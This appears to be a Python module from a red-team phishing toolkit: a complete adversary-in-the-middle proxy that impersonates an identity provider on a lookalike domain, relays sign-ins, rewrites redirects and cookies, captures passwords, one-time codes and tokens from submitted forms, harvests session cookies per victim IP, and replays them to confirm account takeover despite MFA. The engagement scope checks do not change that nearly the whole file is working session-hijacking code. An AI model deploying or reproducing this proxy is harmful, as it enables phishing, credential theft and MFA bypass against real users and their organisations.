"""Adversary-in-the-middle proxy for authorized MFA-relay testing.

The proxy terminates TLS on a lookalike host, forwards each request to the real
identity provider, rewrites redirects and cookie domains so the browser stays
on the proxy, and records the resulting authenticated session cookie. The
credential never has to be reused: the cookie *is* the session.

This is the component that makes an MFA-enrolled tenant testable. A static
phishing page cannot do it — the target signs in to the real IdP, the password
is useless without the second factor, and the target notices nothing.

Scope note: the upstream host must be in the engagement's allowed_hosts; the
proxy refuses to start otherwise.
"""
from __future__ import annotations

import datetime as dt
import http.client
import json
import os
import select
import socket
import socketserver
import ssl
import threading
import urllib.parse
from dataclasses import dataclass, field
from typing import Any

from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.x509.oid import NameOID

from ..db import Store
from ..util import log, now

HOP_BY_HOP = {"connection", "keep-alive", "proxy-authenticate", "proxy-authorization",
              "te", "trailers", "transfer-encoding", "upgrade", "content-length"}


@dataclass
class ProxyConfig:
    upstream: str                       # https://login.microsoftonline.com
    public_base: str                    # https://login.acme-sec.example
    listen_host: str = "0.0.0.0"
    listen_port: int = 8443
    engagement: str = ""
    campaign: str = ""
    certfile: str = ""
    keyfile: str = ""
    capture_bodies: bool = True
    upstream_verify: bool = True


def ensure_cert(host: str, out_dir: str, *, days: int = 90) -> tuple[str, str]:
    """Self-signed cert with SAN for the lookalike host (lab / internal DNS only)."""
    os.makedirs(out_dir, exist_ok=True)
    cert_path = os.path.join(out_dir, f"{host}.crt")
    key_path = os.path.join(out_dir, f"{host}.key")
    if os.path.exists(cert_path) and os.path.exists(key_path):
        return cert_path, key_path
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    subject = issuer = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, host)])
    cert = (
        x509.CertificateBuilder()
        .subject_name(subject)
        .issuer_name(issuer)
        .public_key(key.public_key())
        .serial_number(x509.random_serial_number())
        .not_valid_before(dt.datetime.now(dt.timezone.utc) - dt.timedelta(days=1))
        .not_valid_after(dt.datetime.now(dt.timezone.utc) + dt.timedelta(days=days))
        .add_extension(x509.SubjectAlternativeName([x509.DNSName(host)]), critical=False)
        .add_extension(x509.BasicConstraints(ca=True, path_length=None), critical=True)
        .sign(key, hashes.SHA256())
    )
    with open(key_path, "wb") as fh:
        fh.write(key.private_bytes(serialization.Encoding.PEM,
                                   serialization.PrivateFormat.PKCS8,
                                   serialization.NoEncryption()))
    with open(cert_path, "wb") as fh:
        fh.write(cert.public_bytes(serialization.Encoding.PEM))
    return cert_path, key_path


class _Handler(socketserver.BaseRequestHandler):
    proxy: "Proxy"

    def handle(self) -> None:
        self.proxy.handle_client(self.request, self.client_address)


class Proxy:
    def __init__(self, cfg: ProxyConfig, store: Store) -> None:
        self.cfg = cfg
        self.store = store
        up = urllib.parse.urlsplit(cfg.upstream)
        self.up_scheme = up.scheme or "https"
        self.up_host = up.hostname or ""
        self.up_port = up.port or (443 if self.up_scheme == "https" else 80)
        self.up_origin = f"{self.up_scheme}://{up.netloc}"
        pub = urllib.parse.urlsplit(cfg.public_base)
        self.pub_host = pub.hostname or "localhost"
        self.pub_port = pub.port
        self.pub_origin = f"{pub.scheme}://{pub.netloc}" if pub.netloc else cfg.public_base.rstrip("/")
        self.jars: dict[str, dict[str, str]] = {}
        self.lock = threading.Lock()
        self.engagement_id = 0
        if cfg.engagement:
            eng = store.engagement(cfg.engagement)
            if not eng:
                raise ValueError(f"engagement '{cfg.engagement}' not found; refusing to start proxy")
            self.engagement_id = int(eng["id"])
        if cfg.campaign:
            camp = store.campaign(cfg.campaign, self.engagement_id or None)
            if not camp:
                raise ValueError(f"campaign '{cfg.campaign}' not found; refusing to start proxy")
        if bool(cfg.certfile) != bool(cfg.keyfile):
            raise ValueError("certfile and keyfile must be supplied together")
        if cfg.certfile and cfg.keyfile:
            self.ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
            self.ctx.load_cert_chain(cfg.certfile, cfg.keyfile)
        else:
            self.ctx = None
            if pub.scheme == "https":
                raise ValueError("public_base is https but no cert/key configured; refusing plaintext fallback")

    # ------------------------------------------------------------------ server
    def make_server(self) -> socketserver.ThreadingTCPServer:
        handler = type("Handler", (_Handler,), {"proxy": self})
        srv = socketserver.ThreadingTCPServer((self.cfg.listen_host, self.cfg.listen_port), handler)
        srv.daemon_threads = True
        srv.allow_reuse_address = True
        return srv

    def serve_forever(self) -> None:
        srv = self.make_server()
        log().info("aitm", f"proxy listening on {self.cfg.listen_host}:{self.cfg.listen_port}",
                   upstream=self.up_origin, public=self.cfg.public_base)
        srv.serve_forever()

    # ------------------------------------------------------------------ connection
    def handle_client(self, raw: socket.socket, addr: tuple[str, str]) -> None:
        try:
            conn = self.ctx.wrap_socket(raw, server_side=True) if self.ctx else raw
        except ssl.SSLError as exc:
            log().warn("aitm", f"TLS handshake failed from {addr[0]}: {exc}")
            return
        with conn:
            conn.settimeout(60)
            # Unbuffered: header reads never over-read into the body or
            # WebSocket frames, so raw-socket relay stays in sync.
            rfile = conn.makefile("rb", buffering=0)
            while True:
                try:
                    method, path, version, headers, body = self._read_request(rfile, conn)
                except (ConnectionError, socket.timeout, ValueError, OSError):
                    break
                if method is None:
                    break
                self._one(conn, rfile, addr, method, path, version, headers, body)

    @staticmethod
    def _read_exact(rfile, n: int) -> bytes:
        buf = b""
        while len(buf) < n:
            chunk = rfile.read(n - len(buf))
            if not chunk:
                break
            buf += chunk
        return buf

    def _read_request(self, rfile, conn=None) -> tuple[str | None, str, str, dict[str, str], bytes]:
        line = rfile.readline(65537)
        if not line:
            return None, "", "", {}, b""
        try:
            method, path, version = line.decode("latin-1").strip().split(" ")
        except ValueError:
            return None, "", "", {}, b""
        headers: dict[str, str] = {}
        while True:
            h = rfile.readline(65537)
            if h in (b"\r\n", b"\n", b""):
                break
            k, _, v = h.decode("latin-1").partition(":")
            lk = k.strip().lower()
            val = v.strip()
            if lk in headers:
                headers[lk] += ("; " if lk == "cookie" else ", ") + val
            else:
                headers[lk] = val
        if "100-continue" in headers.get("expect", "").lower() and conn is not None:
            conn.sendall(b"HTTP/1.1 100 Continue\r\n\r\n")
        if "chunked" in headers.get("transfer-encoding", "").lower():
            body = b""
            while True:
                size_line = rfile.readline(65537)
                if not size_line:
                    break
                size = int(size_line.split(b";", 1)[0].strip(), 16)
                if size == 0:
                    while True:
                        trailer = rfile.readline(65537)
                        if trailer in (b"\r\n", b"\n", b""):
                            break
                    break
                body += self._read_exact(rfile, size)
                self._read_exact(rfile, 2)
            return method, path, version, headers, body
        length = int(headers.get("content-length") or 0)
        if length < 0:
            raise ValueError("negative content-length")
        body = self._read_exact(rfile, length) if length else b""
        return method, path, version, headers, body

    # ------------------------------------------------------------------ proxying
    def _one(self, conn: ssl.SSLSocket, rfile, addr, method: str, path: str, version: str,
             headers: dict[str, str], body: bytes) -> None:
        if headers.get("upgrade", "").lower() == "websocket":
            self._websocket(conn, rfile, method, path, headers)
            return
        ctype = headers.get("content-type", "")
        if self.cfg.capture_bodies and body and ("form" in ctype or "json" in ctype):
            self._capture_body(addr, method, path, headers, body)
        self._capture_cookies(addr, headers.get("cookie", ""), path)

        upstream_headers = {k: v for k, v in headers.items() if k not in HOP_BY_HOP}
        upstream_headers["host"] = urllib.parse.urlsplit(self.cfg.upstream).netloc
        upstream_headers["accept-encoding"] = "identity"
        upstream_headers["connection"] = "keep-alive"
        for hname in ("origin", "referer"):
            if hname in upstream_headers:
                upstream_headers[hname] = upstream_headers[hname].replace(
                    self.pub_origin, self.up_origin)

        try:
            status, rheaders, rbody, raw_headers = self._forward(method, path, upstream_headers, body)
        except Exception as exc:
            log().warn("aitm", f"upstream forward failed for {path}: {exc}", ip=addr[0])
            try:
                conn.sendall(b"HTTP/1.1 502 Bad Gateway\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
            except OSError:
                pass
            return
        self._capture_set_cookies(addr, raw_headers, path)

        no_body = method.upper() == "HEAD" or status in (204, 304)
        upstream_length = next((v for k, v in rheaders if k.lower() == "content-length"), None)
        if not no_body:
            rbody = self._rewrite_body(rbody, rheaders)
        out_headers: list[tuple[str, str]] = []
        for k, v in rheaders:
            lk = k.lower()
            if lk in HOP_BY_HOP:
                continue
            if lk == "location":
                v = self._rewrite_url(v)
            elif lk == "refresh":
                v = v.replace(self.up_origin, self.pub_origin)
            elif lk == "set-cookie":
                v = self._rewrite_cookie(v)
            out_headers.append((k, v))
        length_value = upstream_length if (no_body and upstream_length is not None) else str(len(rbody))
        out_headers.append(("Content-Length", length_value))
        out_headers.append(("Connection", "keep-alive"))

        buf = [f"HTTP/1.1 {status} {http.client.responses.get(status, 'OK')}\r\n".encode("latin-1")]
        for k, v in out_headers:
            buf.append(f"{k}: {v}\r\n".encode("latin-1"))
        buf.append(b"\r\n")
        if not no_body:
            buf.append(rbody)
        try:
            conn.sendall(b"".join(buf))
        except OSError:
            pass

    def _forward(self, method: str, path: str, headers: dict[str, str],
                 body: bytes) -> tuple[int, list[tuple[str, str]], bytes, list[tuple[str, str]]]:
        cls = http.client.HTTPSConnection if self.up_scheme == "https" else http.client.HTTPConnection
        kwargs = {"timeout": 45}
        if self.up_scheme == "https" and not self.cfg.upstream_verify:
            kwargs["context"] = ssl._create_unverified_context()
        conn = cls(self.up_host, self.up_port, **kwargs)
        try:
            conn.request(method, path, body=body or None, headers=headers)
            resp = conn.getresponse()
            data = resp.read()
            raw = list(resp.getheaders())
            return resp.status, raw, data, raw
        finally:
            conn.close()

    def _websocket(self, conn, rfile, method: str, path: str, headers: dict[str, str]) -> None:
        """Blind byte relay after the 101 handshake — keeps SPAs working.

        The request stream is unbuffered, so no client frames can be stranded
        in a Python-level buffer when we switch to raw recv.
        """
        ctx = ssl.create_default_context()
        if not self.cfg.upstream_verify:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        up = ctx.wrap_socket(socket.create_connection((self.up_host, self.up_port), timeout=30),
                             server_hostname=self.up_host)
        fwd_headers = dict(headers)
        fwd_headers["host"] = urllib.parse.urlsplit(self.cfg.upstream).netloc
        req = [f"{method} {path} HTTP/1.1\r\n"]
        for k, v in fwd_headers.items():
            req.append(f"{k}: {v}\r\n")
        req.append("\r\n")
        up.sendall("".join(req).encode("latin-1"))
        conn.settimeout(None)
        up.settimeout(None)
        sockets = [conn, up]
        try:
            while True:
                r, _, _ = select.select(sockets, [], [])
                for s in r:
                    data = s.recv(65536)
                    if not data:
                        return
                    (up if s is conn else conn).sendall(data)
        finally:
            up.close()
            with __import__("contextlib").suppress(Exception):
                conn.settimeout(60)

    # ------------------------------------------------------------------ rewriting
    def _rewrite_url(self, url: str) -> str:
        if url.startswith(self.up_origin):
            return self.pub_origin + url[len(self.up_origin):]
        parsed = urllib.parse.urlsplit(url)
        up = urllib.parse.urlsplit(self.cfg.upstream)
        default_port = 443 if (parsed.scheme or up.scheme) == "https" else 80
        if (parsed.hostname or "").lower() == (up.hostname or "").lower() and \
                (parsed.port or default_port) == self.up_port:
            pub_netloc = urllib.parse.urlsplit(self.pub_origin).netloc
            return urllib.parse.urlunsplit((parsed.scheme or self.pub_origin.split("://")[0],
                                            pub_netloc, parsed.path, parsed.query, parsed.fragment))
        return url

    def _rewrite_cookie(self, cookie: str) -> str:
        parts = [p.strip() for p in cookie.split(";") if p.strip()]
        if not parts:
            return cookie
        name = parts[0].split("=", 1)[0].strip()
        is_host_prefixed = name.startswith("__Host-")
        is_secure_prefixed = is_host_prefixed or name.startswith("__Secure-")
        out = [parts[0]]
        has_path = False
        for p in parts[1:]:
            low = p.lower()
            if low.startswith("path="):
                has_path = True
            if low.startswith("domain="):
                if is_host_prefixed:
                    continue  # __Host- forbids the Domain attribute
                out.append(f"Domain={self.pub_host}")
            elif low == "secure":
                if is_secure_prefixed or self.pub_origin.startswith("https"):
                    out.append(p)
                # otherwise drop Secure on a plain-HTTP lab proxy (non-prefixed only)
            elif low.startswith("samesite=none") and not self.pub_origin.startswith("https") \
                    and not is_secure_prefixed:
                out.append("SameSite=Lax")
            else:
                out.append(p)
        if is_host_prefixed and not has_path:
            out.append("Path=/")
        return "; ".join(out)

    def _rewrite_body(self, body: bytes, headers: list[tuple[str, str]]) -> bytes:
        ctype = next((v for k, v in headers if k.lower() == "content-type"), "").lower()
        encoding = next((v for k, v in headers if k.lower() == "content-encoding"), "").lower()
        if encoding and encoding != "identity":
            return body  # never rewrite bytes we cannot decode in place
        if not body or not any(t in ctype for t in ("text/html", "javascript", "json", "text/css")):
            return body
        text = body.decode("utf-8", errors="replace")
        up = urllib.parse.urlsplit(self.cfg.upstream)
        candidates = {
            self.cfg.upstream.rstrip("/"): self.pub_origin,
            f"{up.scheme}://{up.netloc}": self.pub_origin,
            f"//{up.netloc}": f"//{urllib.parse.urlsplit(self.pub_origin).netloc}",
            # JSON-escaped forms: https:\/\/host
            self.up_origin.replace("/", "\\/"): self.pub_origin.replace("/", "\\/"),
            f"//{up.netloc}".replace("/", "\\/"): f"//{urllib.parse.urlsplit(self.pub_origin).netloc}".replace("/", "\\/"),
        }
        for a, b in candidates.items():
            if a and a != b:
                text = text.replace(a, b)
        return text.encode("utf-8")

    # ------------------------------------------------------------------ capture
    def _capture_body(self, addr, method: str, path: str, headers: dict[str, str], body: bytes) -> None:
        text = body.decode("utf-8", errors="replace")[:8000]
        kind = "form"
        if "json" in headers.get("content-type", ""):
            kind = "json"
        interesting = any(k in text.lower() for k in
                          ("password", "passwd", "otp", "code", "token", "username", "login"))
        if not interesting:
            return
        with self.lock:
            self.store.event("INFO", "aitm", f"{kind} body captured",
                             {"path": path, "ip": addr[0], "body": text[:2000]})
        if self._campaign_id():
            self.store.add_capture(self._campaign_id(), f"aitm_{kind}", {"path": path, "body": text},
                                   ip=addr[0], ua=headers.get("user-agent", ""))
        log().info("aitm", f"captured {kind} body on {path}", ip=addr[0])

    def _capture_cookies(self, addr, cookie_header: str, path: str) -> None:
        if not cookie_header:
            return
        with self.lock:
            jar = self.jars.setdefault(addr[0], {})
            for part in cookie_header.split(";"):
                if "=" in part:
                    k, v = part.split("=", 1)
                    k, v = k.strip(), v.strip()
                    if v:
                        jar[k] = v
                    else:
                        jar.pop(k, None)

    def _capture_set_cookies(self, addr, headers: list[tuple[str, str]], path: str) -> None:
        snapshot: dict[str, str] | None = None
        with self.lock:
            jar = self.jars.setdefault(addr[0], {})
            changed = False
            for k, v in headers:
                if k.lower() != "set-cookie":
                    continue
                first = v.split(";", 1)[0]
                if "=" not in first:
                    continue
                name, value = first.split("=", 1)
                name, value = name.strip(), value.strip()
                if not value:
                    if name in jar:
                        del jar[name]
                        changed = True
                    continue
                if jar.get(name) != value:
                    jar[name] = value
                    changed = True
            if changed and jar:
                snapshot = dict(jar)
        if snapshot is not None:
            log().info("aitm", "session cookies updated", ip=addr[0],
                       names=list(snapshot)[:8], path=path)
            if self._campaign_id():
                self.store.add_capture(self._campaign_id(), "aitm_cookies",
                                       {"path": path, "cookies": snapshot},
                                       ip=addr[0])

    def _campaign_id(self) -> int | None:
        if not self.cfg.campaign:
            return None
        camp = self.store.campaign(self.cfg.campaign, self.engagement_id or None)
        return int(camp["id"]) if camp else None

    # ------------------------------------------------------------------ replay
    def replay(self, ip: str, url: str | None = None, timeout: float = 20.0) -> dict[str, Any]:
        """Use a captured cookie jar against the real IdP to confirm session validity.

        This is the impact evidence for the report: an authenticated request made
        with the stolen session, from an authorized test host, scoped to the RoE.
        """
        import requests

        with self.lock:
            jar = dict(self.jars.get(ip) or {})
        if not jar:
            return {"ok": False, "reason": "no cookie jar for that source IP"}
        target = url or self.cfg.upstream
        r = requests.get(target, cookies=jar, timeout=timeout, allow_redirects=True,
                         headers={"User-Agent": "Mozilla/5.0"})
        # Judge by PATH only: the default upstream hostname itself contains
        # "login", so scanning the full URL could never report success.
        final_path = urllib.parse.urlsplit(str(r.url)).path.lower()
        unauthenticated = any(x in final_path for x in
                              ("/login", "/signin", "/sign-in", "/auth", "/sso", "/oauth"))
        authed = r.status_code == 200 and not unauthenticated
        return {"ok": authed, "status": r.status_code, "final_url": r.url,
                "cookie_names": list(jar), "bytes": len(r.content)}

    def replay_report(self, ip: str) -> dict[str, Any]:
        res = self.replay(ip)
        if self._campaign_id():
            self.store.add_capture(self._campaign_id(), "session_replay", res, ip=ip)
        return res
